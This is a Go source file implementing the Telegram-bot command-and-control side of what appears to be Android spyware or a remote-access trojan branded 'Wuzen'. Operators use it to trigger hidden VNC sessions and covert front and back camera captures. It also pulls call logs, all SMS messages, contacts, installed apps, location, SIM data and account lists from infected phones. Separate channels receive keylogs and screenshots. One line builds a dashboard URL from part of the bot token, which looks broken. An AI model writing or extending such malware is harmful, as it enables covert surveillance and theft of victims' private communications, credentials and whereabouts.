package c2

import (
	"context"
	"fmt"
	"strings"
	"sync"

	"github.com/go-telegram-bot-api/telegram-bot-api/v5"
	"wuzengo/pkg/models"
)

// TelegramBot handles Telegram Bot API interactions for C2.
type TelegramBot struct {
	bot      *tgbotapi.BotAPI
	registry Registry
	config   *TelegramConfig
	keyboard tgbotapi.ReplyKeyboardMarkup
	mu       sync.Mutex
}

// TelegramConfig holds Telegram bot configuration.
type TelegramConfig struct {
	MainToken     string
	MainChatID    int64
	NotifyToken   string
	NotifyChatID  int64
	KeylogToken   string
	KeylogChatID  int64
	ScreenToken   string
	ScreenChatID  int64
	UseWebhook    bool
	WebhookURL    string
	WebhookSecret string
}

// NewTelegramBot creates a new TelegramBot instance.
func NewTelegramBot(cfg *TelegramConfig, reg Registry) (*TelegramBot, error) {
	bot, err := tgbotapi.NewBotAPI(cfg.MainToken)
	if err != nil {
		return nil, fmt.Errorf("create bot API: %w", err)
	}
	bot.Debug = false

	tb := &TelegramBot{
		bot:      bot,
		registry: reg,
		config:   cfg,
		keyboard: tgbotapi.NewReplyKeyboard(
			tgbotapi.NewKeyboardButtonRow(
				tgbotapi.NewKeyboardButton("🚀 Open Extended Control Panel"),
				tgbotapi.NewKeyboardButton("💻 Hidden VNC"),
			),
			tgbotapi.NewKeyboardButtonRow(
				tgbotapi.NewKeyboardButton("📃 Get Call Logs"),
				tgbotapi.NewKeyboardButton("📩 Get All Messages"),
			),
			tgbotapi.NewKeyboardButtonRow(
				tgbotapi.NewKeyboardButton("👥 Get Contacts"),
				tgbotapi.NewKeyboardButton("📱 Get All Apps"),
			),
			tgbotapi.NewKeyboardButtonRow(
				tgbotapi.NewKeyboardButton("📍 Get Location"),
				tgbotapi.NewKeyboardButton("📶 Get SIM Info"),
			),
			tgbotapi.NewKeyboardButtonRow(
				tgbotapi.NewKeyboardButton("📸 Front Camera"),
				tgbotapi.NewKeyboardButton("📸 Back Camera"),
			),
			tgbotapi.NewKeyboardButtonRow(
				tgbotapi.NewKeyboardButton("👤 Get Account List"),
				tgbotapi.NewKeyboardButton("🖥️ Get System Info"),
			),
		),
	}
	tb.keyboard.ResizeKeyboard = true
	tb.keyboard.OneTimeKeyboard = false
	return tb, nil
}

// StartPolling starts the Telegram bot polling loop.
func (tb *TelegramBot) StartPolling(ctx context.Context) error {
	u := tgbotapi.NewUpdate(0)
	u.Timeout = 60
	updates := tb.bot.GetUpdatesChan(u)

	for {
		select {
		case <-ctx.Done():
			return ctx.Err()
		case update := <-updates:
			if update.Message == nil {
				continue
			}
			tb.handleMessage(update.Message)
		}
	}
}

// handleMessage processes incoming Telegram messages.
func (tb *TelegramBot) handleMessage(msg *tgbotapi.Message) {
	// Only process messages from the main chat
	if msg.Chat.ID != tb.config.MainChatID {
		tb.bot.Send(tgbotapi.NewMessage(msg.Chat.ID, "✨ Contact @WuzenHQ"))
		return
	}

	text := strings.TrimSpace(msg.Text)
	if text == "" {
		return
	}

	// Map button text to command
	cmdType := mapButtonToCommandType(text)
	if cmdType == models.CmdUnknown {
		// Send unrecognized command response
		tb.sendKeyboard("⚠️ Unrecognized Command")
		return
	}

	// Special handling for "Open Extended Control Panel" and "Hidden VNC"
	if cmdType == models.CmdVNC || msg.Text == "🚀 Open Extended Control Panel" {
		// Send web dashboard URL
		dashboardURL := fmt.Sprintf("http://%s:%d", tb.config.MainToken[:10], 3000)
		msg := tgbotapi.NewMessage(tb.config.MainChatID, fmt.Sprintf("🖥️ %s\n\nPlease click the button below to open.", msg.Text))
		msg.ReplyMarkup = tgbotapi.NewInlineKeyboardMarkup(
			tgbotapi.NewInlineKeyboardRow(
				tgbotapi.NewInlineKeyboardButtonURL(msg.Text, dashboardURL),
			),
		)
		tb.bot.Send(msg)
		return
	}

	// For other commands, we need a device UUID
	// In a real implementation, this would come from forum topic or user selection
	// For now, we'll send a message asking to select a device
	if tb.config.MainChatID != 0 {
		tb.sendKeyboard("✅ Command queued: " + msg.Text + "\n\nNote: Device selection not implemented in test mode.")
	}
}

// mapButtonToCommandType maps keyboard button text to CommandType.
func mapButtonToCommandType(text string) models.CommandType {
	text = strings.TrimSpace(text)
	switch text {
	case "💻 Hidden VNC":
		return models.CmdVNC
	case "📃 Get Call Logs":
		return models.CmdCallLog
	case "📩 Get All Messages":
		return models.CmdAllSMS
	case "👥 Get Contacts":
		return models.CmdContacts
	case "📱 Get All Apps":
		return models.CmdApps
	case "📍 Get Location":
		return models.CmdLocation
	case "📶 Get SIM Info":
		return models.CmdSIMInfo
	case "📸 Front Camera":
		return models.CmdFrontCamera
	case "📸 Back Camera":
		return models.CmdBackCamera
	case "👤 Get Account List":
		return models.CmdAccounts
	case "🖥️ Get System Info":
		return models.CmdSystemInfo
	case "🚀 Open Extended Control Panel":
		return models.CmdUnknown // Handled specially
	default:
		return models.CmdUnknown
	}
}

// sendKeyboard sends a message with the command keyboard.
func (tb *TelegramBot) sendKeyboard(text string) {
	msg := tgbotapi.NewMessage(tb.config.MainChatID, text)
	msg.ReplyMarkup = tb.keyboard
	tb.bot.Send(msg)
}

// SendToMainGroup sends a text message to the main group.
func (tb *TelegramBot) SendToMainGroup(text string) error {
	msg := tgbotapi.NewMessage(tb.config.MainChatID, text)
	msg.ParseMode = tgbotapi.ModeHTML
	_, err := tb.bot.Send(msg)
	return err
}

// SendLocation sends a location to the main group.
func (tb *TelegramBot) SendLocation(chatID int64, lat, lon float64) error {
	loc := tgbotapi.NewLocation(chatID, lat, lon)
	_, err := tb.bot.Send(loc)
	return err
}

// SendPhoto sends a photo to the main group.
func (tb *TelegramBot) SendPhoto(chatID int64, photo []byte) error {
	file := tgbotapi.FileBytes{Name: "photo.jpg", Bytes: photo}
	msg := tgbotapi.NewPhoto(chatID, file)
	_, err := tb.bot.Send(msg)
	return err
}